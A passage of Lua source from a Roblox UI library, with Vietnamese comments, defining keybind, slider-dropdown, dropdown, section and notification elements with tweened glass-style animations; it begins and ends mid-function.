	local white = Color3.new(1, 1, 1)
	local listening = false
	local box, boxStroke
	local function Render()
		if listening then
			box.Text = "..."
			Tween(box, 0.15, { TextTransparency = 0.6 })
			Tween(boxStroke, 0.15, { Color = Theme.Accent, Transparency = 0.2 })
		else
			box.Text = KeyLabel(K.Value)
			Tween(box, 0.15, { TextTransparency = 0 })
			Tween(boxStroke, 0.15, { Color = white, Transparency = 0.75 })
		end
	end

	-- BindCount > 0: UI dang cho gan phim -> phim an/hien UI bi tam khoa (giam sau 1 nhip de tranh kich hoat nham)
	local function EndListen()
		if not listening then return end
		listening = false
		task.defer(function() Library.BindCount = math.max((Library.BindCount or 1) - 1, 0) end)
	end
	local function Cancel()
		EndListen()
		Render()
	end

	function K:SetValue(v)
		local name = Valid(v)
		if not name then return end
		self.Value = name
		EndListen()
		Render()
		Fire(self, name)
	end

	-- nut dat phim: cung kieu + animation voi Button (chi bam dung o nut)
	box, boxStroke = LiquidBox(el, 100, 28, KeyLabel(K.Value), 12, function()
		if listening then
			Cancel()
			return
		end
		if Library._cancelBind then Library._cancelBind() end
		Library._cancelBind = Cancel
		listening = true
		Library.BindCount = (Library.BindCount or 0) + 1
		Render()
	end)

	Connect(UIS.InputBegan, function(input)
		if not listening then return end
		if input.UserInputType ~= Enum.UserInputType.Keyboard then return end
		if input.KeyCode == Enum.KeyCode.Unknown then return end
		if UIS:GetFocusedTextBox() then return end
		K:SetValue(input.KeyCode.Name)
	end)

	Fire(K, K.Value) -- dong bo gia tri mac dinh / da luu ra ngoai (Idx chua gan -> khong ghi file)
	K.Idx = idx
	Library.Options[idx] = K
	return K
end

-- SLIDER DROPDOWN: bam vao -> khung truot xuong (day cac element phia duoi), ben trong la danh sach slider
-- cfg: Title, Description, Open (mo san), Summary (false = tat dong tom tat gia tri), Callback(values, name, value)
--      Items = { { Name, Min, Max, Default, Rounding, Suffix }, ... }
-- Value = { [Name] = number }  (luu config duoc)
function Elements:AddSliderDropdown(idx, cfg)
	local K = NewOption("SliderDropdown", cfg)
	local items = cfg.Items or {}
	local saved = ConfigValue(idx)
	if type(saved) ~= "table" then saved = {} end
	K.Value = {}
	K.Opened = false

	local el, _, descLbl, holder = Element(self.Container, cfg.Title, cfg.Description, 44, cfg.Icon)
	local baseDesc = cfg.Description or ""
	local ROW_H, ROW_GAP, PAD_T, PAD_B = 48, 6, 2, 12
	local KW, KH = 22, 16      -- nut keo luc nghi (giong Slider)
	local LW, LH = 38, 28      -- nut keo luc phong to (kinh)
	local white, black = Color3.new(1, 1, 1), Color3.new(0, 0, 0)
	local n = #items
	local BODY_H = n * ROW_H + math.max(n - 1, 0) * ROW_GAP + PAD_T + PAD_B

	-- nut mui ten: cung kieu + animation voi Button (xoay 180 do khi mo)
	local headerBox, _, headerCtl = LiquidBox(el, 28, 28, "", 12)
	local chev = Chevron(headerBox, UDim2.fromScale(0.5, 0.5), Vector2.new(0.5, 0.5))

	-- phan than: nam duoi header, cao 0 luc dong; el tu gian (AutomaticSize) nen cac element duoi bi day xuong
	local headerH = 34
	local body = Create("Frame", {
		Parent = el, Position = UDim2.fromOffset(0, headerH), Size = UDim2.new(1, 0, 0, 0),
		BackgroundTransparency = 1, BorderSizePixel = 0, ClipsDescendants = true, Visible = false,
	})
	-- content co chieu cao co dinh, neo day vao body: body co/gian thi ca list truot theo (khong chi bi cat)
	local content = Create("Frame", {
		Parent = body, AnchorPoint = Vector2.new(0, 1), Position = UDim2.fromScale(0, 1),
		Size = UDim2.new(1, 0, 0, BODY_H), BackgroundTransparency = 1, BorderSizePixel = 0,
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, ROW_GAP), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", {
			PaddingLeft = UDim.new(0, 12), PaddingRight = UDim.new(0, 12),
			PaddingTop = UDim.new(0, PAD_T), PaddingBottom = UDim.new(0, PAD_B),
		}),
	})

	-- cac hang slider
	local rows, byName = {}, {}
	for i, it in ipairs(items) do
		local r = {
			name = it.Name or ("Item " .. i), min = it.Min or 0, max = it.Max or 100,
			rounding = it.Rounding or 0, suffix = it.Suffix or "", default = it.Default,
		}
		r.cell = Create("Frame", { Parent = content, Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = i })
		r.card = Create("CanvasGroup", { Parent = r.cell, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1 })
		NewLabel(r.card, r.name, 13, Enum.FontWeight.Regular, Theme.Text, 0, {
			Size = UDim2.new(1, 0, 0, 18), AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
		})
		-- o so (vien thuoc kinh, bam vao de nhap gia tri) + thanh keo giong Slider
		r.valLbl = Create("TextBox", {
			Parent = r.card, AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, 0, 0, 34),
			Size = UDim2.fromOffset(60, 24), BackgroundColor3 = white, BackgroundTransparency = 0.9,
			BorderSizePixel = 0, Text = "", ClearTextOnFocus = false, TextSize = 12, FontFace = GetFont(Enum.FontWeight.Medium),
			TextColor3 = Theme.Text, TextXAlignment = Enum.TextXAlignment.Center, ClipsDescendants = true,
		}, { Round(), Stroke(white, 1, 0.8) })
		r.valStroke = r.valLbl:FindFirstChildOfClass("UIStroke")
		r.rail = Create("Frame", {
			Parent = r.card, Position = UDim2.fromOffset(0, 20), Size = UDim2.new(1, -68, 0, 28), BackgroundTransparency = 1,
		})
		r.line = Create("Frame", {
			Parent = r.rail, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.new(1, -LW, 0, 6), BackgroundColor3 = white, BackgroundTransparency = 0.82, BorderSizePixel = 0,
		}, { Round() })
		r.fill = Create("Frame", {
			Parent = r.line, Size = UDim2.new(0, 0, 1, 0), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0,
		}, { Round() })
		r.dot = Create("Frame", {
			Parent = r.line, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0, 0, 0.5, 0),
			Size = UDim2.fromOffset(KW, KH), BackgroundColor3 = white, BorderSizePixel = 0, ZIndex = 3,
		}, { Round(), Stroke(black, 1, 0.85) })
		r.dotStroke = r.dot:FindFirstChildOfClass("UIStroke")
		r.dFX = LensFX(r.dot, UDim.new(1, 0))
		r.lensOn, r.hover, r.editing = false, false, false
		Library:_LensRegister(r.dot, { On = function() return r.lensOn end })
		rows[i] = r
		byName[r.name] = r
	end

	-- dong tom tat gia tri o header
	local function Summary()
		if cfg.Summary == false then return end
		local parts = {}
		for _, r in ipairs(rows) do
			table.insert(parts, r.name .. " " .. tostring(K.Value[r.name]) .. r.suffix)
		end
		local s = table.concat(parts, "  |  ")
		descLbl.Text = (baseDesc ~= "" and (baseDesc .. "\n") or "") .. s
		descLbl.Visible = s ~= "" or baseDesc ~= ""
	end

	local function Apply(r, v, smooth)
		local m = 10 ^ r.rounding
		v = math.clamp(tonumber(v) or r.min, r.min, r.max)
		v = math.floor(v * m + 0.5) / m
		K.Value[r.name] = v
		local frac = (r.max == r.min) and 0 or (v - r.min) / (r.max - r.min)
		if not r.editing then r.valLbl.Text = tostring(v) .. r.suffix end
		local dp = UDim2.new(frac, 0, 0.5, 0)
		local fs = UDim2.new(frac, 0, 1, 0)
		if smooth then
			TweenS(r.dot, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Position = dp })
			TweenS(r.fill, 0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Size = fs })
		else
			r.dot.Position = dp
			r.fill.Size = fs
		end
		return v
	end

	local function SetItem(r, v, smooth)
		local old = K.Value[r.name]
		local nv = Apply(r, v, smooth)
		Summary()
		if nv ~= old then Fire(K, K.Value, r.name, nv) end
	end

	for _, r in ipairs(rows) do
		local v = saved[r.name]
		if type(v) ~= "number" then v = r.default or r.min end
		Apply(r, v, false)
	end
	Summary()

	function K:SetItem(name, v)
		local r = byName[name]
		if r then SetItem(r, v, true) end
	end
	function K:GetItem(name) return self.Value[name] end
	function K:SetValue(t)
		if type(t) ~= "table" then return end
		for name, v in pairs(t) do
			local r = byName[name]
			if r then SetItem(r, v, true) end
		end
	end

	-- keo slider (1 bo xu ly chung cho moi hang) - cung animation voi Slider (nut keo phong to thanh thau kinh)
	local active, activeInput, grabOff, lockedSF
	local function Grow(r, on)
		if on then
			r.lensOn = true
			TweenS(r.dot, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(LW, LH), BackgroundTransparency = 0.5,
			})
			Tween(r.dotStroke, 0.2, { Color = white, Transparency = 0.6 })
			r.dFX:Set(1)
		else
			r.lensOn = false
			local w, h = KW, KH
			if r.hover then w, h = KW + 3, KH + 2 end
			TweenS(r.dot, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, {
				Size = UDim2.fromOffset(w, h), BackgroundTransparency = 0,
			})
			Tween(r.dotStroke, 0.25, { Color = black, Transparency = 0.85 })
			r.dFX:Set(0)
		end
	end
	local function FromX(r, x)
		local w = r.line.AbsoluteSize.X
		if w <= 0 then return end
		local frac = math.clamp((x + grabOff - r.line.AbsolutePosition.X) / w, 0, 1)
		SetItem(r, r.min + (r.max - r.min) * frac, true)
	end
	local function EndDrag()
		if not active then return end
		local r = active
		active, activeInput = nil, nil
		UnlockScroll(lockedSF)
		lockedSF = nil
		Grow(r, false)
	end
	for _, r in ipairs(rows) do
		-- chi nut keo moi bat dau keo duoc (khong nhay nut khi bam vao thanh)
		local dotHit = Create("TextButton", {
			Parent = r.dot, AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.new(1, 16, 1, 14), BackgroundTransparency = 1, Text = "", AutoButtonColor = false,
			BorderSizePixel = 0, ZIndex = 10,
		})
		Connect(dotHit.MouseEnter, function()
			r.hover = true
			if active ~= r then Grow(r, false) end
		end)
		Connect(dotHit.MouseLeave, function()
			r.hover = false
			if active ~= r then Grow(r, false) end
		end)
		Connect(dotHit.InputBegan, function(i)
			if not IsPress(i) or active then return end
			active, activeInput = r, i
			grabOff = (r.dot.AbsolutePosition.X + r.dot.AbsoluteSize.X / 2) - i.Position.X
			lockedSF = LockScroll(el)
			Grow(r, true)
		end)
		-- o so: bam vao de go gia tri
		Connect(r.valLbl.MouseEnter, function()
			if not r.editing then Tween(r.valLbl, 0.15, { BackgroundTransparency = 0.84 }) end
		end)
		Connect(r.valLbl.MouseLeave, function()
			if not r.editing then Tween(r.valLbl, 0.15, { BackgroundTransparency = 0.9 }) end
		end)
		Connect(r.valLbl.Focused, function()
			r.editing = true
			r.valLbl.Text = ""
			Tween(r.valLbl, 0.15, { BackgroundTransparency = 0.78 })
			Tween(r.valStroke, 0.2, { Transparency = 0.3, Thickness = 1.5 })
		end)
		Connect(r.valLbl.FocusLost, function()
			r.editing = false
			local nv = tonumber(r.valLbl.Text)
			if nv then SetItem(r, nv, true) end
			r.valLbl.Text = tostring(K.Value[r.name]) .. r.suffix
			Tween(r.valLbl, 0.15, { BackgroundTransparency = 0.9 })
			Tween(r.valStroke, 0.2, { Transparency = 0.8, Thickness = 1 })
		end)
		Connect(r.valLbl:GetPropertyChangedSignal("Text"), function()
			if not r.editing then return end
			local clean = r.valLbl.Text:gsub("[^%d%.%-]", "")
			if clean ~= r.valLbl.Text then r.valLbl.Text = clean end
		end)
	end
	Connect(UIS.InputChanged, function(i)
		if not active then return end
		if activeInput.UserInputType == Enum.UserInputType.Touch then
			if i ~= activeInput then return end
		elseif i.UserInputType ~= Enum.UserInputType.MouseMovement then
			return
		end
		FromX(active, i.Position.X)
	end)
	Connect(UIS.InputEnded, function(i)
		if not active then return end
		if i == activeInput or (activeInput.UserInputType == Enum.UserInputType.MouseButton1 and i.UserInputType == Enum.UserInputType.MouseButton1) then
			EndDrag()
		end
	end)

	-- header: chi phan header nhan click (khong phu len cac slider ben duoi)
	local hit = Create("TextButton", {
		Parent = el, Position = UDim2.fromOffset(0, 0), Size = UDim2.new(1, 0, 0, headerH), BackgroundTransparency = 1,
		Text = "", AutoButtonColor = false, BorderSizePixel = 0, ZIndex = 10,
	})
	local function Relayout()
		headerH = math.max(34, holder.AbsoluteSize.Y)
		hit.Size = UDim2.new(1, 0, 0, headerH)
		body.Position = UDim2.fromOffset(0, headerH)
		headerBox.Position = UDim2.new(1, -(12 + 14), 0, headerH / 2)
	end
	Connect(holder:GetPropertyChangedSignal("AbsoluteSize"), Relayout)
	Relayout()
	Connect(hit.MouseEnter, function() Tween(el, 0.1, { BackgroundTransparency = 0.83 }) end)
	Connect(hit.MouseLeave, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.87 })
		headerCtl.Up(false)
	end)
	-- nut mui ten nam duoi vung bam cua header -> day su kien bam sang nut de co du animation
	Connect(hit.MouseButton1Down, function()
		Tween(el, 0.1, { BackgroundTransparency = 0.9 })
		headerCtl.Down()
	end)
	Connect(hit.MouseButton1Up, function() Tween(el, 0.1, { BackgroundTransparency = 0.83 }) end)

	-- mo / dong: body truot xuong, cac hang truot + hien lan luot
	local token = 0
	local function SetOpen(v)
		if v == K.Opened then return end
		K.Opened = v
		token += 1
		local my = token
		if v then
			body.Visible = true
			TweenS(body, 0.5, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.new(1, 0, 0, BODY_H) })
			TweenS(chev, 0.4, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Rotation = 180 })
			for i, r in ipairs(rows) do
				r.card.GroupTransparency = 1
				r.card.Position = UDim2.fromOffset(0, -14)
				Delay(0.06 * (i - 1), function()
					if token ~= my or Library.Unloaded then return end
					TweenS(r.card, 0.35, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						GroupTransparency = 0, Position = UDim2.fromOffset(0, 0),
					})
				end)
			end
		else
			-- nguoc lai luc mo: hang cuoi truot len + mo dan truoc, hang dau sau cung, trong khi khung co dan len
			local cnt = #rows
			for i, r in ipairs(rows) do
				Delay(0.03 * (cnt - i), function()
					if token ~= my or Library.Unloaded then return end
					TweenS(r.card, 0.45, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
						GroupTransparency = 1, Position = UDim2.fromOffset(0, -14),
					})
				end)
			end
			TweenS(chev, 0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Rotation = 0 })
			local tw = TweenS(body, 0.5, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Size = UDim2.new(1, 0, 0, 0) })
			On(tw.Completed, function()
				if token == my and not K.Opened then body.Visible = false end
			end)
		end
	end
	Connect(hit.MouseButton1Click, function()
		headerCtl.Up(true)
		SetOpen(not K.Opened)
	end)
	function K:Open() SetOpen(true) end
	function K:Close() SetOpen(false) end
	function K:Toggle() SetOpen(not K.Opened) end

	Fire(K, K.Value) -- dong bo gia tri mac dinh / da luu ra ngoai (Idx chua gan -> khong ghi file)
	K.Idx = idx
	Library.Options[idx] = K
	if cfg.Open then SetOpen(true) end
	return K
end

-- DROPDOWN (liquid): chi bam DUNG o dropdown moi mo. Danh sach la kinh mo, hien o RIA PHAI cua UI (khong de len UI)
function Elements:AddDropdown(idx, cfg)
	local D = NewOption("Dropdown", cfg)
	D.Values = cfg.Values or {}
	D.Multi = cfg.Multi and true or false
	D.Value = D.Multi and {} or nil
	-- ClickOrder (chi Multi): true = phan gioi thieu (Description) cua dropdown hien item da chon theo luot: item 1 -> item 2 -> ...; false = nhu cu
	D.ClickOrder = (D.Multi and cfg.ClickOrder) and true or false
	D.Order = {}
	local function SyncOrder(arr)
		local order, seen = {}, {}
		local function add(v)
			if D.Value[v] and not seen[v] then
				seen[v] = true
				table.insert(order, v)
			end
		end
		if arr and #arr > 0 then
			for _, v in ipairs(arr) do add(v) end
		else
			for _, v in ipairs(D.Order) do add(v) end
		end
		for _, v in ipairs(D.Values) do add(v) end
		D.Order = order
	end
	local el, _, descLbl = Element(self.Container, cfg.Title, cfg.Description, 136, cfg.Icon)
	local baseDesc = cfg.Description or ""
	-- nut chon: cung kieu + animation voi Button (giu = phong to thau kinh, nha = bung ve + tia sang)
	local box = LiquidBox(el, 120, 28, "", 12)
	-- chu nam trong TextLabel rieng (khong dung UIPadding tren box vi no thu nho ca vien cau vong / tia sang)
	local text = Create("TextLabel", {
		Parent = box, BackgroundTransparency = 1, Position = UDim2.fromOffset(10, 0), Size = UDim2.new(1, -34, 1, 0),
		Text = "--", TextSize = 12, FontFace = GetFont(Enum.FontWeight.Medium), TextColor3 = Theme.Text,
		TextTruncate = Enum.TextTruncate.AtEnd, TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 7,
	})
	local chev = Chevron(box, UDim2.new(1, -10, 0.5, 0), Vector2.new(0.5, 0.5))

	local function Display()
		if D.Multi then
			local out = {}
			for _, v in ipairs(D.Values) do if D.Value[v] then table.insert(out, v) end end
			text.Text = #out > 0 and table.concat(out, ", ") or "--"
		else
			text.Text = D.Value ~= nil and tostring(D.Value) or "--"
		end
		-- ClickOrder: ghi thu tu chon vao phan gioi thieu
		if D.Multi and D.ClickOrder then
			local chain = {}
			for _, v in ipairs(D.Order) do if D.Value[v] then table.insert(chain, tostring(v)) end end
			local line = table.concat(chain, " -> ")
			local full = baseDesc
			if line ~= "" then full = (baseDesc ~= "" and (baseDesc .. "\n") or "") .. line end
			descLbl.Text = full
			descLbl.Visible = full ~= ""
		end
	end

	local refresh
	function D:SetValue(v)
		if D.Multi then
			local new = {}
			if type(v) == "table" then
				for k, val in pairs(v) do
					if type(k) == "number" then new[val] = true elseif val then new[k] = true end
				end
			end
			D.Value = new
			SyncOrder(type(v) == "table" and v or nil)
		else
			D.Value = v
		end
		Display()
		if refresh then refresh() end
		Fire(D, D.Value)
	end
	function D:SetValues(vals) D.Values = vals or {} end

	local holder, blocker, holderGlass, holderLens
	-- [VA 3] connection rieng cho moi lan mo dropdown, khai bao TRUOC Close
	local openConns = {}
	local function Close()
		if not D.Opened then return end
		D.Opened = false
		for _, c in ipairs(openConns) do
			pcall(function() c:Disconnect() end)
		end
		table.clear(openConns)
		TweenS(chev, 0.25, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, { Rotation = 0 })
		if blocker then SafeDestroy(blocker) blocker = nil end
		local h, hg, hl = holder, holderGlass, holderLens
		holder, holderGlass, holderLens, refresh = nil, nil, nil, nil
		if h then
			local function Kill()
				if hg then Library:_GlassUnregister(hg) end
				if hl then Library:_GlassUnregister(hl) end
				SafeDestroy(h)
			end
			if Library.AnimOff then
				Kill()
				return
			end
			local st = h:FindFirstChildOfClass("UIStroke")
			if st then TweenS(st, 0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.In, { Transparency = 1 }) end
			local tw = TweenS(h, 0.2, Enum.EasingStyle.Quint, Enum.EasingDirection.In, {
				Size = UDim2.fromOffset(h.Size.X.Offset, 0), BackgroundTransparency = 1,
			})
			On(tw.Completed, Kill)
		end
	end
	local function Open()
		D.Opened = true
		local function C(sig, fn)
			local c = On(sig, fn)
			table.insert(openConns, c)
			return c
		end
		TweenS(chev, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Rotation = 180 })
		local gui = GetGui()
		blocker = Create("TextButton", {
			Parent = gui, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 49, AutoButtonColor = false,
		})
		C(blocker.MouseButton1Click, Close)
		local main = el:FindFirstAncestor("Window")
		local n = #D.Values
		local h = math.min(n, 6) * 38 + 4
		local w = 170
		local usc = Library._uiScale or 1
		-- vi tri: RIA PHAI cua UI (het cho thi sang ria trai), thang hang voi o dropdown
		local function Target()
			local vp = gui.AbsoluteSize
			local bp = box.AbsolutePosition
			local x
			if main and main.Parent then
				local mp, ms = main.AbsolutePosition, main.AbsoluteSize
				x = mp.X + ms.X + 8
				if x + w * usc > vp.X - 4 then
					local lx = mp.X - w * usc - 8
					x = (lx >= 4) and lx or math.max(4, vp.X - w * usc - 4)
				end
			else
				x = math.clamp(bp.X + box.AbsoluteSize.X + 8, 4, math.max(4, vp.X - w * usc - 4))
			end
			local y = math.clamp(bp.Y, 4, math.max(4, vp.Y - h * usc - 4))
			return x, y
		end

		local tier = Library.TierId
		local gp = Library.GlassParams[tier]
		local bgColor, bgT, rimColor, rimTarget, radius
		if tier == 0 then
			bgColor, bgT, rimColor, rimTarget, radius = Theme.DropdownHolder, 0.05, Theme.DropdownBorder, 0, 7
		else
			bgColor, bgT, rimColor, rimTarget, radius = Color3.fromRGB(34, 34, 42), math.clamp(gp.bgT - 0.1, 0.25, 0.8), Color3.new(1, 1, 1), 0.7, 14
		end
		local x, y = Target()
		holder = Create("Frame", {
			Parent = gui, Position = UDim2.fromOffset(x, y), Size = UDim2.fromOffset(w, 0), ZIndex = 50,
			BackgroundColor3 = bgColor, BackgroundTransparency = 1, BorderSizePixel = 0, ClipsDescendants = true,
		}, { Corner(radius), Stroke(rimColor, 1, 1), Create("UIScale", { Scale = usc }) })
		holderGlass = Library:_GlassRegister(holder, { Radius = function() return radius * usc end })
		holderLens = Library:_LensRegister(holder, { On = function() return D.Opened end })
		LensFX(holder, UDim.new(0, radius)):Set(1)
		if tier > 0 then
			Create("Frame", {
				Parent = holder, Size = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = Color3.new(1, 1, 1),
				BackgroundTransparency = gp.sheenT + 0.04, BorderSizePixel = 0,
			}, { Create("UIGradient", {
				Rotation = 90, Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0), NumberSequenceKeypoint.new(1, 1) }),
			}) })
		end
		TweenS(holder, 0.32, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
			Size = UDim2.fromOffset(w, h), BackgroundTransparency = bgT,
		})
		TweenS(holder:FindFirstChildOfClass("UIStroke"), 0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out, { Transparency = rimTarget })

		-- bam theo UI khi keo cua so; UI bi an thi dong luon
		local lastX, lastY = x, y
		C(RunService.RenderStepped, function()
			if not holder then return end
			if main and (not main.Parent or not main.Visible) then
				Close()
				return
			end
			local tx, ty = Target()
			if tx ~= lastX or ty ~= lastY then
				lastX, lastY = tx, ty
				holder.Position = UDim2.fromOffset(tx, ty)
			end
		end)

		local scroll = Create("ScrollingFrame", {
			Parent = holder, Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, BorderSizePixel = 0,
			ScrollBarThickness = 3, ScrollBarImageColor3 = Color3.new(1, 1, 1), ScrollBarImageTransparency = 0.9,
			CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y,
		}, {
			Create("UIListLayout", { Padding = UDim.new(0, 4), SortOrder = Enum.SortOrder.LayoutOrder }),
			Create("UIPadding", {
				PaddingTop = UDim.new(0, 4), PaddingLeft = UDim.new(0, 4), PaddingRight = UDim.new(0, 4), PaddingBottom = UDim.new(0, 4),
			}),
		})
		-- item chon: giong tab chon (nen sang + vien, chu ro; item khac chu mo 0.4). Do hoa thap: them thanh xanh ben trai
		local items = {}
		local glass = tier > 0
		local white = Color3.new(1, 1, 1)
		local selBg = glass and 0.8 or 0.89
		for i, v in ipairs(D.Values) do
			local function IsSel() return (D.Multi and D.Value[v]) or (not D.Multi and D.Value == v) end
			local b = Create("TextButton", {
				Parent = scroll, Size = UDim2.new(1, 0, 0, 34), BackgroundColor3 = white,
				BackgroundTransparency = 1, Text = "", AutoButtonColor = false, LayoutOrder = i, BorderSizePixel = 0,
			}, { Corner(tier == 0 and 6 or 9) })
			local bStroke = Stroke(glass and white or Theme.ElementBorder, 1, 1)
			bStroke.Parent = b
			local lbl = NewLabel(b, tostring(v), 13, Enum.FontWeight.Medium, Theme.Text, 1, {
				Position = UDim2.fromOffset(2, 0), Size = UDim2.new(1, -20, 1, 0), AutomaticSize = Enum.AutomaticSize.None, TextWrapped = false,
			})
			local lscale = Create("UIScale", { Parent = lbl, Scale = 1 })
			local pill = Create("Frame", {
				Parent = b, AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 0, 0.5, 0),
				Size = UDim2.fromOffset(3, 0), BackgroundColor3 = Theme.Accent, BorderSizePixel = 0, Visible = false,
			}, { Corner(2) })
			local fx = LensFX(b, UDim.new(0, tier == 0 and 6 or 9))
			local it = { b = b, pill = pill, stroke = bStroke, lbl = lbl, fx = fx, shown = false }
			items[v] = it
			-- muc truot vao + hien dan (tat animation: hien ngay)
			if Library.AnimOff then
				it.shown = true
				lbl.TextTransparency = IsSel() and 0 or 0.4
				lbl.Position = UDim2.fromOffset(12, 0)
			else
				Delay(0.04 * (i - 1) + 0.05, function()
					if lbl.Parent then
						it.shown = true
						TweenS(lbl, 0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.Out, {
							TextTransparency = IsSel() and 0 or 0.4, Position = UDim2.fromOffset(12, 0),
						})
					end
				end)
			end
			C(b.MouseEnter, function()
				if not IsSel() then Tween(b, 0.1, { BackgroundTransparency = 0.95 }) end
			end)
			C(b.MouseLeave, function()
				if not IsSel() then Tween(b, 0.1, { BackgroundTransparency = 1 }) end
				if glass then TweenS(lscale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 }) end
			end)
			C(b.MouseButton1Down, function()
				if glass then TweenS(lscale, 0.25, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1.14 }) end
			end)
			C(b.MouseButton1Click, function()
				TweenS(lscale, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Scale = 1 })
				if D.Multi then
					local new = {}
					for k in pairs(D.Value) do new[k] = true end
					new[v] = (not new[v]) or nil
					D:SetValue(new)
				else
					D:SetValue(v)
					Close()
				end
			end)
		end
		refresh = function()
			for v, it in pairs(items) do
				local sel = (D.Multi and D.Value[v]) or (not D.Multi and D.Value == v)
				sel = sel and true or false
				if sel and not glass then
					it.pill.Visible = true
					TweenS(it.pill, 0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out, { Size = UDim2.fromOffset(3, 14) })
				else
					it.pill.Visible = false
					it.pill.Size = UDim2.fromOffset(3, 0)
				end
				Tween(it.b, 0.15, { BackgroundTransparency = sel and selBg or 1 })
				Tween(it.stroke, 0.15, { Transparency = (sel and not glass) and 0.5 or 1 })
				if it.shown then Tween(it.lbl, 0.15, { TextTransparency = sel and 0 or 0.4 }) end
				it.fx:Set((sel and glass) and 0.6 or 0)
			end
		end
		refresh()
	end

	-- chi o nut (box) moi bam duoc, bam cho khac tren hang khong mo
	Connect(box.MouseButton1Click, function()
		if D.Opened then Close() else Open() end
	end)

	local saved = ConfigValue(idx)
	local def = cfg.Default
	local fromSaved = false
	if saved ~= nil then
		if D.Multi then
			if type(saved) == "table" then def = saved fromSaved = true end
		else
			for _, v in ipairs(D.Values) do
				if v == saved then def = saved fromSaved = true break end
			end
		end
	end
	if D.Multi then
		local dict = {}
		if type(def) == "table" then
			for k, val in pairs(def) do
				if type(k) == "number" then dict[val] = true elseif val then dict[k] = true end
			end
		end
		D.Value = dict
		SyncOrder(type(def) == "table" and def or nil)
	else
		if not fromSaved and type(def) == "number" then def = D.Values[def] end
		D.Value = def
	end
	Display()
	if fromSaved then Fire(D, D.Value) end
	D.Idx = idx
	Library.Options[idx] = D
	return D
end

function Elements:AddSection(title)
	local holder = Create("Frame", {
		Parent = self.Container, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1,
		LayoutOrder = NextOrder(self.Container),
	}, {
		Create("UIListLayout", { Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder }),
		Create("UIPadding", { PaddingTop = UDim.new(0, 4) }),
	})
	NewLabel(holder, title or "Section", 13, Enum.FontWeight.SemiBold, Theme.SubText, 0, { LayoutOrder = 0 })
	local content = Create("Frame", {
		Parent = holder, Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1, LayoutOrder = 1,
	}, { Create("UIListLayout", { Padding = UDim.new(0, 6), SortOrder = Enum.SortOrder.LayoutOrder }) })
	return setmetatable({ Container = content }, Elements)
end

----------------------------------------------------------------------
-- Notify
----------------------------------------------------------------------
local NotifyHolder
local function EnsureNotifyHolder()
	if not NotifyHolder or not NotifyHolder.Parent then
		NotifyHolder = Create("Frame", {
			Name = "Notifications", Parent = GetGui(), AnchorPoint = Vector2.new(1, 1),
			Position = UDim2.new(1, -16, 1, -16), Size = UDim2.new(0, 310, 1, -32), BackgroundTransparency = 1,
		}, { Create("UIListLayout", {
			Padding = UDim.new(0, 8), VerticalAlignment = Enum.VerticalAlignment.Bottom, SortOrder = Enum.SortOrder.LayoutOrder,
		}) })
	end
	return NotifyHolder
end

-- The thong bao dang kinh (cung phong cach voi popup Dropdown): bo tron lon, vien sang, vet sang tren dinh.
local function NotifyCard(wrap)
	local tier = Library.TierId
	local gp = Library.GlassParams[tier]
	local bgColor, bgT, rimColor, rimT, radius
	if tier == 0 then
		bgColor, bgT, rimColor, rimT, radius = Theme.DropdownHolder, 0.08, Theme.DropdownBorder, 0, 10
	else
		bgColor, bgT, rimColor, rimT, radius = Color3.fromRGB(34, 34, 42), math.clamp(gp.bgT - 0.1, 0.25, 0.8), Color3.new(1, 1, 1), 0.7, 14
	end
	local card = Create("Frame", {
		Parent = wrap, Position = UDim2.new(1, 30, 0, 0), Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
		BackgroundColor3 = bgColor, BackgroundTransparency = bgT, BorderSizePixel = 0,
	}, { Corner(radius), Stroke(rimColor, 1, rimT) })
	if tier > 0 then
		-- vet sang nua tren
		Create("Frame", {
			Parent = card, Size = UDim2.new(1, 0, 0.5, 0), BackgroundColor3 = Color3.new(1, 1, 1),
